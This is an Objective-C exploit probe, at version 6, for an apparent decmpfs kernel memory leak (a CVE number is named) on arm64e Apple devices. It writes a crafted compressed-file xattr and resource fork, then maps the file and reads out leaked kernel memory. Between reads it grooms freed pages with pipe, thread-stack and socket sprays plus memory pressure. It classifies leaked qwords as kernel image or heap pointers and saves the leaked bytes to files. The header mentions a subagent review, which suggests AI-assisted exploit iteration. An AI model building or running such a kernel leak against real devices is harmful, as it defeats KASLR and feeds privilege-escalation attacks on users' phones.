// ProbeDecmpfs.m — CVE-2026-132412 type-10 (Stored) decmpfs leak, v6
//
// v6 (after the subagent review of v5):
//   - metric is now PAC-aware: a qword is a KVA candidate when bits 47:32 are
//     in [0xffdc,0xfffb] (VM_MIN_KERNEL_ADDRESS..VM_MAX_KERNEL_ADDRESS), NOT
//     when top16 == 0xffff (PAC overwrites top16 on arm64e).
//     buckets: img  = hi in [0xfff0,0xfff3]   (LOW_GLOBALS: slid image+globals)
//              heap = hi in [0xffdc,0xffef]   (kalloc / stacks ...)
//              oth  = hi in [0xfff4,0xfffb]   (rest of kernel VA)
//     plus pac (KVA with top16 != 0xffff) and aligned (q & 7 == 0) counts.
//   - LOCKSTEP: every round is  spray/free -> madvise(WILLNEED) -> touch the
//     chunk-1 byte -> read the leaked 64 KiB -> msync(MS_INVALIDATE).
//     (v5 sprayed once and then ran 32 leak rounds; the first round eats the
//      sprayed pages and later rounds see nothing.)
//   - spray objects chosen to return whole pages to the GLOBAL page free
//     list (zone-internal objects such as ipc.port / IOSurfaceRootUserClient
//     never go back there — that is why v5's spray did nothing):
//       p1: pipe buffers filled with the PIPEMK01 marker (kmem, freed on close)
//       p2: thread stacks (128 threads per round, join -> stack_collect)
//       p3: datagram socket send buffers (mbuf kmem)
//   - the marker count (mk) is a direct test of the "freed page -> file UPL"
//     pipeline: if a marker-filled pipe page comes back as our file page, mk>0.
//
// Still needs: real smock smoke checks (aa / bb) and the "own fill" check so
// that a round whose page is just our own chunk-1 0xBB data is not saved.

#import <Foundation/Foundation.h>
#import <fcntl.h>
#import <unistd.h>
#import <errno.h>
#import <string.h>
#import <stdint.h>
#import <stdlib.h>
#import <stdio.h>
#import <pthread.h>
#import <sched.h>
#import <mach/mach.h>
#import <IOKit/IOKitLib.h>
#import <sys/mman.h>
#import <sys/stat.h>
#import <sys/xattr.h>
#import <sys/socket.h>
#import <netinet/in.h>
#import <netinet/ip.h>
#import "ProbeLog.h"
#import "Probes.h"

#ifndef F_SETPIPE_SZ
#define F_SETPIPE_SZ 1031
#endif

#define DEC_CHUNK 65536u
#define DEC_SIZE  (2u * DEC_CHUNK)

static uint8_t g_rsrc[12 + 17 + 1 + DEC_CHUNK];
static uint8_t g_readbuf[DEC_SIZE];
static uint8_t g_fill[DEC_CHUNK];

static const char DEC_MARK[8] = { 'P','I','P','E','M','K','0','1' };

static NSString *DecDocs(void) {
    NSArray *d = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    return d.firstObject ?: NSTemporaryDirectory();
}

// ---- KVA classification (PAC aware) ----------------------------------------
// return 1 = img/LOW_GLOBALS, 2 = heap, 3 = other kernel VA, 0 = not a KVA
static int DecPtrClass(uint64_t q) {
    uint32_t hi = (uint32_t)((q >> 32) & 0xffff);
    if (hi < 0xffdc || hi > 0xfffb) return 0;
    if (q == ~0ULL) return 0;
    if (hi <= 0xffef) return 2;   /* heap / kernel stacks */
    if (hi <= 0xfff3) return 1;   /* img / LOW_GLOBALS */
    return 3;                     /* other kernel VA */
}

static int DecCountMarker(const uint8_t *p, size_t n) {
    int c = 0;
    for (size_t i = 0; i + 8 <= n; ) {
        if (memcmp(p + i, DEC_MARK, 8) == 0) { c++; i += 8; } else i++;
    }
    return c;
}

// ---------------- sprays (lockstep: called before every round) -------------

static volatile int g_go = 0;

static void *SprayThreadFn(void *arg) {
    (void)arg;
    while (!g_go) sched_yield();
    return NULL;
}

static int SprayThreads(int n) {
    pthread_t *tids = calloc((size_t)n, sizeof(pthread_t));
    if (!tids) return 0;
    g_go = 0;
    int got = 0;
    for (int i = 0; i < n; i++) {
        if (pthread_create(&tids[got], NULL, SprayThreadFn, NULL) == 0) got++;
    }
    usleep(20000);
    g_go = 1;
    for (int i = 0; i < got; i++) pthread_join(tids[i], NULL);
    free(tids);
    return got;
}

// pipe buffers: allocate kmem pages, fill them with the marker, then close
// both ends -> the pages go back to the global page free list.
static int SprayPipes(int npipes) {
    int got = 0;
    for (int i = 0; i < npipes; i++) {
        int fds[2];
        if (pipe(fds) != 0) break;
        fcntl(fds[1], F_SETPIPE_SZ, 1 << 20);        // try to grow
        fcntl(fds[1], F_SETFL, O_NONBLOCK);
        for (;;) {
            ssize_t w = write(fds[1], g_fill, sizeof(g_fill));
            if (w <= 0) break;
        }
        close(fds[0]);
        close(fds[1]);
        got++;
    }
    return got;
}

static int SpraySockets(int n) {
    int got = 0;
    for (int i = 0; i < n; i++) {
        int s = socket(AF_INET, SOCK_DGRAM, 0);
        if (s < 0) break;
        struct sockaddr_in sa;
        memset(&sa, 0, sizeof sa);
        sa.sin_family = AF_INET;
        sa.sin_port = htons(9);
        sa.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
        (void)sendto(s, g_fill, sizeof(g_fill), 0, (struct sockaddr *)&sa, sizeof sa);
        close(s);
        got++;
    }
    return got;
}

// ---------------- one leak round ------------------------------------------

typedef struct {
    uint64_t kva, img, heap, oth, pac, al, marker;
    int saved, klog;
} DecStats;

static void DecOneRound(const char *phase, int it, uint8_t *m, NSString *docs, DecStats *st) {
    madvise(m, DEC_SIZE, MADV_WILLNEED);
    volatile uint8_t touch = m[DEC_CHUNK];
    (void)touch;

    const uint8_t *leak = m + 16;
    size_t n = DEC_CHUNK - 16;
    uint64_t nz = 0;
    uint64_t ckva = 0, cimg = 0, cheap = 0, coth = 0, cpac = 0, cal = 0;
    uint64_t pf[3] = {0, 0, 0};
    for (size_t k = 0; k < n; k++) if (leak[k]) nz++;
    for (size_t k = 0; k + 8 <= n; k += 8) {
        uint64_t q; memcpy(&q, leak + k, 8);
        int c = DecPtrClass(q);
        if (!c) continue;
        ckva++;
        if (c == 1) cimg++;
        else if (c == 2) cheap++;
        else coth++;
        if ((q >> 48) != 0xffff) cpac++;
        if ((q & 7) == 0) cal++;
        if (pf[0] == 0) pf[0] = q;
        else if (pf[1] == 0 && q != pf[0]) pf[1] = q;
        else if (pf[2] == 0 && q != pf[0] && q != pf[1]) pf[2] = q;
    }
    int mk = DecCountMarker(leak, n);
    int sanity_aa = (m[0] == 0xAA && m[1] == 0xAA && m[15] == 0xAA);
    int sanity_bb = (m[DEC_CHUNK + 1] == 0xBB);
    int own_fill  = (leak[0] == 0xBB && leak[1] == 0xBB && leak[2] == 0xBB && leak[3] == 0xBB);

    [[ProbeLog shared] log:@"decmpfs: %s it=%d nz=%llu kva=%llu img=%llu heap=%llu oth=%llu pac=%llu al=%llu mk=%d aa=%d bb=%d head=%08x",
        phase, it, (unsigned long long)nz, (unsigned long long)ckva,
        (unsigned long long)cimg, (unsigned long long)cheap, (unsigned long long)coth,
        (unsigned long long)cpac, (unsigned long long)cal,
        mk, sanity_aa, sanity_bb,
        (unsigned)(leak[0] | leak[1]<<8 | leak[2]<<16 | leak[3]<<24)];

    if (ckva > 0 && st->klog < 30) {
        st->klog++;
        [[ProbeLog shared] log:@"decmpfs: %s it=%d ptrs 0x%016llx 0x%016llx 0x%016llx", phase, it,
            (unsigned long long)pf[0], (unsigned long long)pf[1], (unsigned long long)pf[2]];
    }

    st->kva += ckva; st->img += cimg; st->heap += cheap; st->oth += coth;
    st->pac += cpac; st->al += cal; st->marker += (uint64_t)mk;

    int save = 0;
    if (mk > 0 && st->saved < 30) save = 1;
    if (ckva > 0 && st->saved < 20) save = 1;
    if ((!own_fill && nz > 256) && st->saved < 10) save = 1;
    if (save) {
        NSString *fn = [NSString stringWithFormat:@"leak_%s_%02d.bin", phase, it];
        NSData *d = [NSData dataWithBytes:leak length:n];
        if ([d writeToFile:[docs stringByAppendingPathComponent:fn] atomically:YES]) st->saved++;
    }
    msync(m, DEC_SIZE, MS_INVALIDATE);
}

static void DecRoundsPlain(const char *phase, uint8_t *m, int nloops, NSString *docs, DecStats *st) {
    for (int it = 0; it < nloops; it++) DecOneRound(phase, it, m, docs, st);
}

typedef int (*SprayFn)(void);

static void DecRoundsLockstep(const char *phase, uint8_t *m, int nloops, NSString *docs,
                              DecStats *st, SprayFn spray) {
    for (int it = 0; it < nloops; it++) {
        if (spray) (void)spray();
        DecOneRound(phase, it, m, docs, st);
    }
}

static int SprayPipeCall(void) { return SprayPipes(8); }
static int SprayThreadCall(void) { return SprayThreads(128); }
static int SpraySocketCall(void) { return SpraySockets(8); }

// Force the pageout-GC thread to wake (it is the only caller of stack_collect).
static void DecPressure(size_t mb) {
    size_t sz = mb * 1024 * 1024;
    uint8_t *q = mmap(NULL, sz, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
    if (q == MAP_FAILED) return;
    for (size_t i = 0; i < sz; i += 4096) q[i] = (uint8_t)(i >> 12);
    munmap(q, sz);
}

// ---------------- entry -----------------------------------------------------

void ProbeDecmpfs(void) {
    NSString *docs = DecDocs();
    NSString *path = [docs stringByAppendingPathComponent:@"decmpfs_leak.bin"];
    const char *p = path.fileSystemRepresentation;

    [[ProbeLog shared] log:@"decmpfs: start path=%@", path];

    for (size_t i = 0; i < sizeof g_fill; i++) g_fill[i] = (uint8_t)DEC_MARK[i % 8];

    uint8_t hdr[16] = { 'f','p','m','c', 10,0,0,0, 0x00,0x00,0x02,0x00, 0,0,0,0 };
    uint32_t table[3] = { 12, 12 + 17, (uint32_t)sizeof(g_rsrc) };
    memcpy(g_rsrc, table, sizeof(table));
    g_rsrc[12] = 0xCC; memset(g_rsrc + 13, 0xAA, 16);
    g_rsrc[29] = 0xCC; memset(g_rsrc + 30, 0xBB, DEC_CHUNK);

    unlink(p);
    int fd = open(p, O_CREAT | O_TRUNC | O_RDWR, 0644);
    if (fd < 0) { [[ProbeLog shared] log:@"decmpfs: open fail errno=%d", errno]; return; }
    int r1 = fsetxattr(fd, "com.apple.decmpfs", hdr, sizeof(hdr), 0, 0);
    int r2 = fsetxattr(fd, "com.apple.ResourceFork", g_rsrc, sizeof(g_rsrc), 0, 0);
    int r3 = fchflags(fd, 0x20);
    [[ProbeLog shared] log:@"decmpfs: xattr decmpfs=%d rsrc=%d chflags=%d", r1, r2, r3];
    if (r1 || r2 || r3) { close(fd); return; }
    close(fd);

    fd = open(p, O_RDONLY);
    if (fd < 0) return;
    ssize_t rn = read(fd, g_readbuf, sizeof(g_readbuf));
    [[ProbeLog shared] log:@"decmpfs: read -> %zd%s", rn, rn <= 0 ? " PATCHED" : " DECODER-ACCEPTED"];
    if (rn <= 0) { close(fd); return; }

    uint8_t *m = mmap(NULL, DEC_SIZE, PROT_READ, MAP_SHARED, fd, 0);
    if (m == MAP_FAILED) { close(fd); return; }

    DecStats st; memset(&st, 0, sizeof st);

    // p0: baseline
    DecRoundsPlain("p0", m, 8, docs, &st);
    [[ProbeLog shared] log:@"decmpfs: phase p0 done kva=%llu img=%llu heap=%llu mk=%llu saved=%d",
        (unsigned long long)st.kva, (unsigned long long)st.img, (unsigned long long)st.heap,
        (unsigned long long)st.marker, st.saved];
    memset(&st, 0, sizeof st);

    // p1: pipe marker lockstep (pipeline calibration)
    DecRoundsLockstep("p1", m, 12, docs, &st, SprayPipeCall);
    [[ProbeLog shared] log:@"decmpfs: phase p1 done kva=%llu img=%llu heap=%llu mk=%llu saved=%d",
        (unsigned long long)st.kva, (unsigned long long)st.img, (unsigned long long)st.heap,
        (unsigned long long)st.marker, st.saved];
    memset(&st, 0, sizeof st);

    // p2: thread churn, sleep, then leak (stack pages only reach the free
    // list via stack_collect, which vm_pageout's GC thread calls)
    for (int rep = 0; rep < 2; rep++) {
        int got = SprayThreads(256);
        [[ProbeLog shared] log:@"decmpfs: p2 rep=%d threads=%d, sleep 2s", rep, got];
        usleep(2000000);
        DecRoundsPlain("p2", m, 8, docs, &st);
    }
    [[ProbeLog shared] log:@"decmpfs: phase p2 done kva=%llu img=%llu heap=%llu mk=%llu saved=%d",
        (unsigned long long)st.kva, (unsigned long long)st.img, (unsigned long long)st.heap,
        (unsigned long long)st.marker, st.saved];
    memset(&st, 0, sizeof st);

    // p3: memory pressure (wake pageout GC -> stack_collect), then leak
    for (int rep = 0; rep < 2; rep++) {
        DecPressure(256);
        [[ProbeLog shared] log:@"decmpfs: p3 rep=%d pressure 256MB done", rep];
        usleep(500000);
        DecRoundsPlain("p3", m, 8, docs, &st);
    }
    [[ProbeLog shared] log:@"decmpfs: phase p3 done kva=%llu img=%llu heap=%llu mk=%llu saved=%d",
        (unsigned long long)st.kva, (unsigned long long)st.img, (unsigned long long)st.heap,
        (unsigned long long)st.marker, st.saved];
    memset(&st, 0, sizeof st);

    // p4: threads + pressure combo
    for (int rep = 0; rep < 2; rep++) {
        (void)SprayThreads(256);
        DecPressure(256);
        [[ProbeLog shared] log:@"decmpfs: p4 rep=%d threads+pressure done", rep];
        usleep(1500000);
        DecRoundsPlain("p4", m, 8, docs, &st);
    }
    [[ProbeLog shared] log:@"decmpfs: phase p4 done kva=%llu img=%llu heap=%llu mk=%llu saved=%d",
        (unsigned long long)st.kva, (unsigned long long)st.img, (unsigned long long)st.heap,
        (unsigned long long)st.marker, st.saved];

    munmap(m, DEC_SIZE);
    close(fd);
    [[ProbeLog shared] log:@"decmpfs: done"];
}
